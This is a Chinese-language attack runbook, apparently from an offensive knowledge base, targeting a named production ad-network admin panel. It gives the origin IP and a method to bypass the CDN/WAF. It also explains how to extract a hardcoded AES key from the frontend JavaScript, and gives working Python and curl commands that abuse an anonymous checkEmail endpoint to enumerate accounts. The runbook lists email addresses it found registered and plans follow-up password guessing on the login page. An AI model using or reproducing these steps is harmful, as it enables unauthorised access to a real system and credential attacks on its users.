## 前置条件
1. 目标：T1 广告联盟生产管理后台 `officialadmin.t1t1.com`，真实源站 `18.138.108.53`（AWS ap-southeast-1），91ddos Xcdn 前置抗D/WAF，但源站 nginx vhost 直接对公网开放 443，且接受 `Host: officialadmin.t1t1.com`（旁路 CDN 见库内条目 id=724）。
2. 本机可出网直连该源站，必要时走平台记录代理或加 `--noproxy '*'`。
3. API 统一 AES-256-GCM 信封加密，密钥硬编码在前端 JS，hex 前缀 `aa2ff4b8`（完整 32 字节从 `assets/index-*.js` 提取，构建 hash 会变，先抓 HTML 定位最新 bundle 再 grep `Uint8Array.from`）。
4. checkEmail 端点完全匿名：无需 token/Cookie/验证码/签名。

## 请求 / 命令

### ① 验证密钥有效性（可选但推荐，一次即可）
```bash
curl -sk --resolve officialadmin.t1t1.com:443:18.138.108.53 \
  https://officialadmin.t1t1.com/api/admin-api/system/user/getUserDetail
```
返回 92B base64 密文；用密钥解密 → `{"code":10,"msg":"login.token.invalid"}`，证明密钥正确、能解开服务端信封。

### ② 匿名邮箱存在性探测（oracle 本体）
```bash
# python 加密：nonce=12B, AESGCM(key).encrypt(nonce, json, None) → base64(nonce||ct||tag)
python3 - <<'PY'
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
import json, os, base64
key = bytes.fromhex("<32字节密钥，hex 以 aa2ff4b8 开头>")   # 从前端 assets/index-*.js 提取
def enc(obj):
    nonce = os.urandom(12)
    ct = AESGCM(key).encrypt(nonce, json.dumps(obj).encode(), None)
    return base64.b64encode(nonce + ct).decode()
print(enc({"loginEmail": "admin@admin.com"}))
PY

BODY=$(上述输出)
curl -sk --resolve officialadmin.t1t1.com:443:18.138.108.53 \
  https://officialadmin.t1t1.com/api/admin-api/auth/v1/user/checkEmail \
  -X POST -H 'Content-Type: application/json' --data "$BODY"
```
响应为 base64 密文，用同密钥解密。

## 判据
1. 解密响应 → `{"code":0,"msg":"操作成功","data":{"isExists":true}}` → 邮箱已注册。
2. `{"code":0,...,"data":{"isExists":false}}` → 邮箱未注册。
3. isExists 真假分叉成立（非恒定值）= 无 token 邮箱存在性 oracle 成立。
4. 实测命中清单：`admin@admin.com`、`ops@devadcs01.top` → isExists=true（生产后台账号库中存在）；`admin@t1t1.com`、`test@t1t1.com`、`anxia@t1t1.com`、`anxia@devadcs01.top`、`waka@devadcs01.top`、`daliang@devadcs01.top` → isExists=false。

## 价值与后续
- 对后台账号做规模化存在性测绘（判定哪些邮箱已注册），为登录面定向口令验证提供高置信账号清单。
- 与源站直连（旁路 CDN WAF）组合：先直连源站，再匿名调 checkEmail 枚举账号。
- 已注册账号转登录面口令验证（登录面 code:26/27/29 判读见库内 officialadmin 登录条目）。

## 失败常见原因
1. 未 `--resolve` 直连源站 / 走了 CDN：被 91ddos Xcdn 拦截或返回非源站内容；用 `--noproxy '*'` 并显式 `--resolve 18.138.108.53`。
2. 明文 JSON 直接 POST 会返回 `DECRYPT_FAIL`（服务端信封要求 AES-GCM）；必须按 `nonce(12B)||ct||tag(16B)` 结构加密后 base64。
3. 密钥提取错 bundle：前端构建 hash 会变，先抓 HTML 定位最新 `assets/index-*.js` 再 grep `Uint8Array.from`。
4. 解密报 MAC check failed：确认 nonce 取密文前 12 字节、无 AAD、tag 取末 16 字节，且 body 去掉外层引号（部分接口返回带引号 base64）。